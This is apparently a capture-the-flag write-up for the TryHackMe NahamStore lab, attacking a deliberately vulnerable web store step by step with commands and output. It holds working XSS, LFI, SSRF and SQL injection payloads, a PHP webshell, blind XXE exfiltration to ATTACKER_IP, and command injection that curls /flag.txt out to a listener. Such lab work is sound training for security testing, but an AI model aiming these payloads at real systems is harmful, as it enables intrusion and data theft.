# [NahamStore](https://tryhackme.com/room/nahamstore)

In this room you will learn the basics of bug bounty hunting and web application hacking

NahamStore has been created to test what you've learnt with [NahamSec's](https://twitter.com/nahamsec) "Intro to Bug Bounty Hunting and Web Application Hacking" [Udemy Course](http://bugbounty.nahamsec.training/). Deploy the machine and once you've got an IP address move onto the next step!

# Setup

To start the challenge you'll need to add an entry into your `/etc/hosts` or `c:\windows\system32\drivers\etc\hosts` file pointing to your deployed TryHackMe box.

For Example:

```
10.114.162.205 nahamstore.thm
```

When enumerating subdomains you should perform it against the **nahamstore.com domain**. When you find a subdomain you'll need to add an entry into your `/etc/hosts` or `c:\windows\system32\drivers\etc\hosts` file pointing towards your deployed TryHackMe box IP address and substitute `.com` for `.thm`. For example if you discover the subdomain `whatever.nahamstore.com` you would add the following entry:

```
10.114.162.205 something.nahamstore.thm
```

You'll now be able to view `http://something.nahamstore.thm` in your browser.

The tasks can be performed in any order but we suggest starting with subdomain enumeration.

# Recon

Using a combination of subdomain enumeration, brute force, content discovery and fuzzing find all the subdomains you can and answer the below questions.

### Jimmy Jones SSN

1. Port scan.

```bash
nmap -p- -sVC nahamstore.thm
```

**Results:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 84:6e:52:ca:db:9e:df:0a:ae:b5:70:3d:07:d6:91:78 (RSA)
|   256 1a:1d:db:ca:99:8a:64:b1:8b:10:df:a9:39:d5:5c:d3 (ECDSA)
|_  256 f6:36:16:b7:66:8e:7b:35:09:07:cb:90:c9:84:63:38 (ED25519)
80/tcp   open  http    nginx 1.14.0 (Ubuntu)
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-title: NahamStore - Home
| http-cookie-flags:
|   /:
|     session:
|_      httponly flag not set
8000/tcp open  http    nginx 1.18.0 (Ubuntu)
| http-robots.txt: 1 disallowed entry
|_/admin
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: nginx/1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

2. Passive subdomain enumeration against the real domain.

```bash
subfinder -d nahamstore.com -all -silent
```

**Results:**

```
marketing.nahamstore.com
stock.nahamstore.com
nahamstore-2020.nahamstore.com
dev.12345678.nahamstore.com
metric.12345678.nahamstore.com
www.nahamstore.com
shop.nahamstore.com
test.12345678.nahamstore.com
s3.12345678.nahamstore.com
fls.12345678.nahamstore.com
12345678.nahamstore.com
```

3. `nahamstore-2020` exists but hints at a dev sibling. Guess common sibling names by brute-forcing the `Host` header. The `-fw 125` filter removes the wildcard default page.

```bash
printf "nahamstore-2020-dev\nnahamstore-2020-staging\nnahamstore-2020-test\nnahamstore-2020-api\nnahamstore-dev\nnahamstore-api\nnahamstore-2021\nnahamstore-staging\n" > ns-hosts.txt
ffuf -u http://nahamstore.thm/ -H "Host: FUZZ.nahamstore.thm" -w ns-hosts.txt -fw 125
```

**Results:**

```
nahamstore-2020-dev     [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 50ms]
```

4. Add every discovered host to `/etc/hosts`.

```bash
sudo sed -i '$ s/$/ www.nahamstore.thm shop.nahamstore.thm marketing.nahamstore.thm stock.nahamstore.thm nahamstore-2020.nahamstore.thm nahamstore-2020-dev.nahamstore.thm 12345678.nahamstore.thm dev.12345678.nahamstore.thm metric.12345678.nahamstore.thm test.12345678.nahamstore.thm s3.12345678.nahamstore.thm fls.12345678.nahamstore.thm/' /etc/hosts
```

5. Content discovery on the dev host. `--dont-filter` is needed because this host returns empty 200/302 bodies that the auto-filter would otherwise swallow.

```bash
feroxbuster -u http://nahamstore-2020-dev.nahamstore.thm/ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  --dont-filter -C 404,502 -n
```

**Results:**

```
200 GET 0l 0w 0c http://nahamstore-2020-dev.nahamstore.thm/
302 GET 0l 0w 0c http://nahamstore-2020-dev.nahamstore.thm/api => http://nahamstore-2020-dev.nahamstore.thm/api/
```

6. Enumerate under `/api/`.

```bash
feroxbuster -u http://nahamstore-2020-dev.nahamstore.thm/api/ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  --dont-filter -C 404,502 -n
```

**Results:**

```
302      GET        0l        0w        0c http://nahamstore-2020-dev.nahamstore.thm/api => http://nahamstore-2020-dev.nahamstore.thm/api/
302      GET        0l        0w        0c http://nahamstore-2020-dev.nahamstore.thm/api/customers => http://nahamstore-2020-dev.nahamstore.thm/api/customers/
```

7. The endpoint tells you the parameter it wants.

```bash
curl http://nahamstore-2020-dev.nahamstore.thm/api/customers/
```

```json
["customer_id is required"]
```

8. The endpoint has no access control (IDOR). Read customer 2.

```bash
curl -s "http://nahamstore-2020-dev.nahamstore.thm/api/customers/?customer_id=2"
```

**Results:**

```json
{
  "id": 2,
  "name": "Jimmy Jones",
  "email": "jd.jones1997@yahoo.com",
  "tel": "501-392-5473",
  "ssn": "521-61-6392"
}
```

---

**Answer:** `521-61-6392`

# XSS

We've put quite a few XSS vulnerabilities into the web application. See if you can find them all and answer the questions below.

### Enter an URL (including parameters) of an endpoint that is vulnerable to XSS

1. Run parameter discovery against the marketing host. It finds a hidden `error` parameter that reflects its value unescaped.

```bash
arjun -u http://marketing.nahamstore.thm/
```

**Results:**

```
[✓] parameter detected: error, based on: body length
[+] Parameters found: error
```

**Answer:** `http://marketing.nahamstore.thm/?error=`

---

### What HTTP header can be used to create a Stored XXS

1. Register and log in on `http://nahamstore.thm`.

2. Place an order, sending a marker in the `User-Agent` on the final checkout request.

```
POST /basket HTTP/1.1
Host: nahamstore.thm
User-Agent: zzcanary
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 37
Origin: http://nahamstore.thm
Sec-GPC: 1
Connection: keep-alive
Referer: http://nahamstore.thm/basket
Cookie: session=f1e4b617edbd740e48f2eeccc8d5ecfd; token=e27a613fe991a0586e58414e9b939a96
Upgrade-Insecure-Requests: 1
Priority: u=0, i

address_id=5&card_no=1234123412341234
```

3. Open the order and look for the marker.

```bash
curl -s -b "session=f1e4b617edbd740e48f2eeccc8d5ecfd; token=e27a613fe991a0586e58414e9b939a96" \
  http://nahamstore.thm/account/orders/5 | grep -n zzcanary
```

**Results:**

```
83:                        <div>User Agent:<strong> zzcanary</strong></div>
```

**Answer:** `User-Agent`

---

### What HTML tag needs to be escaped on the product page to get the XSS to work?

The `name` parameter is reflected raw inside the `<title>` element, so you close the title tag before injecting.

```
http://nahamstore.thm/product?id=1&name=</title><script>alert(1)</script>
```

**Answer:** `title`

---

### What JavaScript variable needs to be escaped to get the XSS to work?

On `/search`, the `q` value is written into `var search = '...';`. The single quote is not escaped (angle brackets are), so you break out of the string.

```
http://nahamstore.thm/search?q=';alert(1);//
```

**Answer:** `search`

---

### What hidden parameter can be found on the shop home page that introduces an XSS vulnerability.

On `/`, passing `q` reflects into the search box `value="..."` attribute with the double quote unescaped, so you break out of the attribute with an event handler.

```
http://nahamstore.thm/?q=%22%20onmouseover=%22alert(1)
```

**Answer:** `q`

---

### What HTML tag needs to be escaped on the returns page to get the XSS to work?

The `return_info` field is stored and rendered inside a `<textarea>`.

1. Submit a return with `Return Information` set to `</textarea><script>alert(1)</script>`.
2. View the created return, e.g. `http://nahamstore.thm/returns/5?auth=e4da3b7fbbce2345d7772b0674a318d5`.

**Answer:** `textarea`

---

### What is the value of the H1 tag of the page that uses the requested URL to create an XSS

The 404 page reflects the requested path into the body unescaped.

```
http://nahamstore.thm/<script>alert(1)</script>
```

**Answer:** `Page Not Found`

---

### What other hidden parameter can be found on the shop which can introduce an XSS vulnerability

On the product page, the discount-code field is read from a GET `discount` parameter and reflected inside a `value="..."` attribute.

```
http://nahamstore.thm/product?id=1&discount=" onmouseover="alert(1)
```

**Answer:** `discount`

---

# Open Redirect

Find two URL parameters that produce an Open Redirect

### Open Redirect One

`r` is read straight into the `Location` header.

```bash
curl -si "http://nahamstore.thm/?r=https://example.com/" | grep -i '^location'
```

**Answer:** `r`

---

### Open Redirect Two

The add-address flow honours a `redirect_url` query parameter on the POST, read from the query string.

```bash
curl -si -b "session=<SESSION>; token=<TOKEN>" -X POST \
  "http://nahamstore.thm/account/addressbook?redirect_url=https://example.com/" \
  --data 'new_address_title=Mr&new_address_fname=a&new_address_lname=a&new_address_line1=a&new_address_line2=a&new_address_line3=a&new_address_state=a&new_address_zipcode=12345' \
  | grep -i '^location'
```

```
Location: https://example.com/
```

**Answer:** `redirect_url`

---

# CSRF

It's possible to change other users data just by getting them to visit a website you've crafted. Explore the web apps forms to find what could be vulnerable to a CSRF attack.

### What URL has no CSRF protection

The change-password form has only a `change_password` field, no token at all.

```html
<input class="form-control" name="change_password" type="password" />
```

**Answer:** `http://nahamstore.thm/account/settings/password`

---

### What field can be removed to defeat the CSRF protection

The change-email form carries a `csrf_protect` hidden field. The server only validates it when present, so removing the field bypasses the check.

**Answer:** `csrf_protect`

---

### What simple encoding is used to try and CSRF protect a form

The token values are just base64, not a secret. Decode the outer value, then the inner `data` value.

```bash
echo 'eyJkYXRhIjoiZXlKMWMyVnlYMmxrSWpvMExDSjBhVzFsYzNSaGJYQWlPaUl4TnprME5UWTVNRFE0SW4wPSIsInNpZ25hdHVyZSI6IjRmZDlhOGU3OTQ3MzI2OGMyODdkMDMzNDA0OGZiOGU5In0=' | base64 -d
```

```json
{
  "data": "eyJ1c2VyX2lkIjo0LCJ0aW1lc3RhbXAiOiIxNzk0NTY5MDQ4In0=",
  "signature": "4fd9a8e79473268c287d0334048fb8e9"
}
```

```bash
echo 'eyJ1c2VyX2lkIjo0LCJ0aW1lc3RhbXAiOiIxNzk0NTY5MDQ4In0=' | base64 -d
```

```json
{ "user_id": 4, "timestamp": "1794569048" }
```

**Answer:** `base64`

---

# IDOR

In the web application, you'll find two IDOR vulnerabilities that allow you to read other users information.

1. An existing user has an address in New York, find the first line of the address.
2. The date and time of order ID 3

### First Line of Address

The basket's shipping-address selection trusts the `address_id` you submit, with no ownership check. Add an item first so the shipping block renders, then walk the address ids (your own was 5, the others belong to other users).

```bash
C="session=<SESSION>; token=<TOKEN>"

curl -s -b "$C" -X POST "http://nahamstore.thm/product?id=1&name=x" --data "add_to_basket=1" -o /dev/null

for a in 1 2 3 4; do
  echo "== $a"
  curl -s -b "$C" -X POST http://nahamstore.thm/basket --data "address_id=$a" \
    | grep -A2 "Shipping Address"
done
```

`address_id=3` returns Jimmy Jones, New York, `160 Broadway`.

**Answer:** `160 Broadway`

---

### Order ID 3 date and time

The PDF receipt endpoint looks the order up by the integer value of `id` but checks ownership against a `user_id`. URL-encoding the `&` makes `id` hold the literal string `3&user_id=3`, which slips past the ownership check.

```bash
curl -s -b "$C" -X POST http://nahamstore.thm/pdf-generator \
  --data "what=order&id=3%26user_id=3" -o order3.pdf
pdftotext order3.pdf -
```

```
Order Id: 3
Order Date: 22/02/2021 11:42:13
```

**Answer:** `22/02/2021 11:42:13`

---

# Local Fle Inclusion

Somewhere in the application is an endpoint which allows you to read local files. We've placed a document at /lfi/flag.txt for you to find the contents.

### LFI Flag

The image loader at `/product/picture/?file=` reads files off disk. It strips `../` once and non-recursively, so `....//` collapses back to `../` after the strip and defeats the filter.

```bash
curl -s "http://nahamstore.thm/product/picture/?file=....//....//....//....//....//lfi/flag.txt"
```

<img width="827" height="64" alt="SCREEN01" src="https://github.com/user-attachments/assets/6b811dc4-d083-4bfe-8996-15393512389c" />

---

# SSRF

The application has an SSRF vulnerability, see how you can exploit it to view an API that shouldn't be available.
Answer the questions below

### Credit Card Number For Jimmy Jones

The Check Stock feature posts to `/stockcheck` and fetches `http://<server>/product/<id>`. The `server` value must start with `stock.nahamstore.thm`, so bypass it with a userinfo `@` and a trailing `#` to truncate the appended `/product/<id>` path.

1. Confirm the bypass. This hits `127.0.0.1` and returns the store home page instead of the stock JSON.

```bash
curl -s -X POST http://nahamstore.thm/stockcheck \
  --data "product_id=1&server=stock.nahamstore.thm@127.0.0.1#"
```

2. Reach the internal-only API. It lists its endpoints.

```bash
curl -s -X POST http://nahamstore.thm/stockcheck \
  --data "product_id=1&server=stock.nahamstore.thm@internal-api.nahamstore.thm#"
```

```json
{ "server": "internal-api.nahamstore.com", "endpoints": ["/orders"] }
```

3. List the orders to get their hashes.

```bash
curl -s -X POST http://nahamstore.thm/stockcheck \
  --data "product_id=1&server=stock.nahamstore.thm@internal-api.nahamstore.thm/orders#"
```

4. Open each order hash from that list until you find Jimmy Jones. His record holds the card number.

```bash
curl -s -X POST http://nahamstore.thm/stockcheck \
  --data "product_id=1&server=stock.nahamstore.thm@internal-api.nahamstore.thm/orders/<order_hash>#"
```

**Answer:** `5190216301622131`

---

### XXE

Somewhere in the application. there is an endpoint that is vulnerable to an XXE attack. You can use this vulnerability to retrieve files on the server. We've hidden a flag in /flag.txt to find.

### XXE Flag

The stock API parses the POST body as XML when you add `?xml` and an XML content type. It expects an `X-Token` element in the body. Define an external entity for `/flag.txt` and place it in `X-Token`; the file contents come back inside the `<error>` message.

```bash
curl -s -X POST "http://stock.nahamstore.thm/product/1?xml" \
  -H "Content-Type: application/xml; charset=utf-8" \
  --data '<?xml version="1.0"?>
<!DOCTYPE data [ <!ELEMENT data ANY> <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<data><X-Token>&xxe;</X-Token></data>'
```

<img width="702" height="165" alt="SCREEN02" src="https://github.com/user-attachments/assets/8ac96019-38fe-44f4-b037-d0f9813176c5" />

### Blind XXE Flag

The Timesheet Upload at `/staff` parses the uploaded XLSX. Nothing is reflected, so exfiltrate out-of-band through a remote DTD. Use your `tun0` VPN IP so the box can call back.

1. Create the external DTD `xxe.dtd` in the directory your web server serves.

```xml
<!ENTITY % d SYSTEM "php://filter/convert.base64-encode/resource=/flag.txt">
<!ENTITY % c "<!ENTITY rrr SYSTEM 'http://ATTACKER_IP:8000/%d;'>">
```

2. Build the weaponized spreadsheet. Inject the DOCTYPE above the `<workbook>` element in `xl/workbook.xml`, then repack. Pack with `zip -r out *`, not `zip -r out .`; the `.` form produces an archive the parser rejects with "XLSX files only!".

```bash
python3 -c "import openpyxl; openpyxl.Workbook().save('blank.xlsx')"
mkdir XXE && cd XXE && unzip -o ../blank.xlsx >/dev/null
sed -i 's|<workbook|<!DOCTYPE cdl [<!ELEMENT cdl ANY ><!ENTITY % asd SYSTEM "http://ATTACKER_IP:8000/xxe.dtd">%asd;%c;]><cdl>\&rrr;</cdl><workbook|' xl/workbook.xml
zip -r ../blind.xlsx * >/dev/null && cd ..
```

3. Start the listener (serves the DTD and logs the exfil callback).

```bash
python3 -m http.server 8000
```

4. Upload the file. `staff_user` is required alongside the file.

```bash
curl -s -b "session=<SESSION>; token=<TOKEN>" \
  -F "staff_user=1" -F "timesheet=@blind.xlsx" \
  http://nahamstore.thm/staff
```

5. The listener logs two hits: the DTD fetch, then the flag as a base64 path.

```
GET /xxe.dtd HTTP/1.0" 200
GET /e2Q2YjIyY2IzZTM3YmVmMzJkODAwMTA1YjExMTA3ZDhmfQo= HTTP/1.0" 404
```

6. Decode.

```bash
echo "e2Q2YjIyY2IzZTM3YmVmMzJkODAwMTA1YjExMTA3ZDhmfQo=" | base64 -d
```

<img width="923" height="137" alt="SCREEN03" src="https://github.com/user-attachments/assets/1b95f056-a778-4359-9395-5cefb885ae1a" />

---

# RCE

Find ways to run commands on the webserver. You'll find the flags in /flag.txt

### First RCE flag

The admin panel on port 8000 edits the marketing campaign pages, which are rendered as PHP. Plant a webshell in a campaign body.

1. Log in to the admin panel.

```
http://nahamstore.thm:8000/admin/login     admin : admin
```

2. Edit a campaign and set its body to a PHP webshell.

```php
<?php echo "<pre>"; system($_REQUEST['cmd']); echo "</pre>"; ?>
```

3. Request that campaign's public URL on the marketing host with a `cmd` parameter.

```bash
curl -s "http://marketing.nahamstore.thm/09c2afcff60bb4dd3af7c5c5d74a482f?cmd=cat%20/flag.txt"
```

<img width="1162" height="150" alt="SCREEN04" src="https://github.com/user-attachments/assets/940149ee-f547-425b-95cb-a736c1833208" />

---

### Second RCE flag

The PDF receipt endpoint passes the raw `id` string to a shell command, and it looks the order up by the integer prefix of `id`. You need a real order you own, then append `$()` command substitution. It is blind, so exfiltrate to your listener. Use a logged-in store account for the cookies.

```bash
C="session=<SESSION>; token=<TOKEN>"

# 1. add a shipping address
curl -s -b "$C" -X POST http://nahamstore.thm/account/addressbook \
  --data 'new_address_title=Mr&new_address_fname=a&new_address_lname=a&new_address_line1=a&new_address_line2=a&new_address_line3=a&new_address_state=a&new_address_zipcode=12345' -o /dev/null

# find the address id you just created (for example 6)
curl -s -b "$C" http://nahamstore.thm/account/addressbook | grep -oE 'delete_address_id" value="[0-9]+'

# 2. add an item to the basket
curl -s -b "$C" -X POST "http://nahamstore.thm/product?id=1&name=x" --data "add_to_basket=1" -o /dev/null

# 3. check out with that address id, which creates the order
curl -si -b "$C" -X POST http://nahamstore.thm/basket \
  --data "address_id=6&card_no=1234123412341234" | grep -i '^location'
# Location: /account/orders/4

# 4. confirm your order id
curl -s -b "$C" http://nahamstore.thm/account/orders | grep -oE 'orders/[0-9]+'
# orders/4
```

Start the listener, then run the injection using your order id as the base.

```bash
# listener (serves nothing, just logs the callbacks)
python3 -m http.server 8000

# 5. confirm execution, expect GET /pwned in the listener log
curl -s -b "$C" -X POST http://nahamstore.thm/pdf-generator \
  --data "what=order" \
  --data-urlencode 'id=4$(curl http://192.168.149.191:8000/pwned)'

# 6. exfil the flag, base64 keeps it URL-safe
curl -s -b "$C" -X POST http://nahamstore.thm/pdf-generator \
  --data "what=order" \
  --data-urlencode 'id=4$(curl http://192.168.149.191:8000/?f=$(cat /flag.txt | base64 -w0))'
```

Decode the `?f=` value from the listener log.

```bash
echo 'ezkzMTI1ZTJhODQ1YTM4YzNlMTUzMWY3MmMyNTBlNjc2fQo=' | base64 -d
```

<img width="960" height="224" alt="SCREEN05" src="https://github.com/user-attachments/assets/aa90dbf6-54eb-490e-b406-c5bf52b73227" />

---

# SQL Injection

There are 2 SQL Injection vulnerabilities somewhere in the NahamStore domain. One will return data to the page and the other is blind. The flags can be found in the database tables called sqli_one & sql_two in the column name flag.

### Flag 1

In-band injection in `product?id=`. A single quote throws a MySQL error. It is UNION injectable with 5 columns, and the table is `sqli_one`.

```bash
sqlmap -u "http://nahamstore.thm/product?id=1" -p id --batch --dbms=mysql
sqlmap -u "http://nahamstore.thm/product?id=1" -p id --batch --dbms=mysql --dump -T sqli_one -C flag
```

<img width="817" height="142" alt="SCREEN06" src="https://github.com/user-attachments/assets/eac0c8c2-f977-4b73-8108-2475d382722a" />

---

### Flag 2 ( blind )

Blind injection in the `order_number` field of the `POST /returns` form, table `sqli_two`. The default sqlmap level misses it, so use `--level 5 --risk 3`.

```bash
sqlmap -u "http://nahamstore.thm/returns" \
  --data="order_number=1&return_reason=1&return_info=1" \
  -b "session=<SESSION>; token=<TOKEN>" \
  --level 5 --risk 3 --batch --threads 10 \
  -D nahamstore -T sqli_two -C flag --dump
```

<img width="887" height="192" alt="SCREEN07" src="https://github.com/user-attachments/assets/506bef9b-5b03-43b7-8a11-2f307e6913ed" />
